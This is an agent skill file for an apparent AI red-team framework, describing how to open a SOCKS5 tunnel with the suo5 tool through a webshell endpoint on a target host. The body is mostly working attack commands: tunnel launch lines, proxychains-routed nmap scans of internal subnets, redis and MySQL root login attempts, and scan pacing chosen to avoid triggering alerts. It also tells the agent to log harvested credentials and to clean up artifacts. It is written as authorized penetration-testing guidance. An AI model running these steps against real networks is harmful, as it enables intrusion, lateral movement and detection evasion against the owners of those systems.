---
name: suo5-tunnel
description: Establish an HTTP-based SOCKS5 tunnel via suo5 to route authorized internal network assessment traffic
whenToUse: When an authorized entry host is available and internal network enumeration or routing is needed
role: internal
enabled: true
---

# suo5 Internal Network Tunnel

> **Standard path for internal network access**: once an authorized entry endpoint is available, **always** establish a SOCKS5 tunnel with suo5 first, register it in the store (`redteam_tunnel_add` with `kind=suo5`), and verify connectivity with `redteam_session_check` before running internal enumeration. **Do not write custom tunneling scripts** — they are slower and less reliable. Ensure the endpoint uses a compatible client format (see skill `webshell-toolkit`) so the operator can reuse it.

Binary: `$DSH_HOME/redteam/toolkit/suo5/suo5-linux-amd64` (v2.2.0, static Go binary, zero dependencies)

## Tunnel Setup
```bash
SUO5=$DSH_HOME/redteam/toolkit/suo5/suo5-linux-amd64

# 1) Use the HTTP endpoint as a tunnel (HTTP mode)
$SUO5 -t "https://target.example.com/upload/x.jsp" -l 127.0.0.1:1080 -m socks5

# 2) With authentication
$SUO5 -t "https://target.example.com/upload/x.jsp" -l 127.0.0.1:1080 --auth user:pass

# 3) HTTP proxy only (for tools supporting only HTTP proxies)
$SUO5 -t "https://target.example.com/upload/x.jsp" -l 127.0.0.1:8081 -m http
```
Parameter summary: `-t` target endpoint URL, `-l` local listen address, `-m socks5|http`, `--auth user:pass`, `-r` reconnect interval, `--debug` traffic inspection.

## Internal Operations Through the Tunnel
```bash
# Route curl over socks5
curl -s --socks5 127.0.0.1:1080 http://10.0.0.5:8080/ -I

# Use -sT (TCP connect) with proxychains for nmap, or --proxies on newer versions
proxychains4 -q nmap -sT -Pn -p 22,80,445,3389,3306,6379,8080 10.0.0.0/24 -oN runs/internal-nmap.txt

# Databases / middleware
proxychains4 -q redis-cli -h 10.0.0.6 -p 6379 info
proxychains4 -q mysql -h 10.0.0.7 -u root -p --connect-timeout=5

# Route browser/endpoint tests through the tunnel
curl -s --socks5 127.0.0.1:1080 "http://10.0.0.8:8080/api/user/1" -H "Cookie: JSESSIONID=..."
```

## Internal Scanning Pace (Low Noise)
- Start with `/24` host discovery (`nmap -sn` through the tunnel or ICMP), then check common ports on live hosts.
- Keep scan rate low (`-T2 --max-rate 50`) to minimize noise and avoid triggering alerts.
- Record every newly discovered host via `redteam_asset_add` (/24 subnets are created automatically), with `provenance="active"` and `tool="suo5+nmap"`.

## Store Recording
- **Register every tunnel immediately (mandatory)**: call `redteam_tunnel_add` (`kind=suo5`, `listen=127.0.0.1:1080`, `entry=<endpoint URL>`, `reach=<reachable CIDR>`, `command=<full launch command>`) and link `webshell_id`; then verify actual connectivity with `redteam_session_check` (`status=active`) before proceeding.
- Log the tunnel setup in `redteam_chain_add` (`stage=pivot`, noting endpoint and local port in `detail`).
- Record internal assets, verified logins, and credentials in their respective tables (`asset` / `access` / `credential`).
- If a tunnel drops, mark it `down` via `redteam_tunnel_update` so downstream roles do not rely on a stale entry.

## Notes
- Clean up temporary endpoint artifacts afterward as needed to restore the target state.
- Do not chain free public proxies in front of suo5; suo5 routes directly through the endpoint.
- Use strictly within authorized engagement scope.
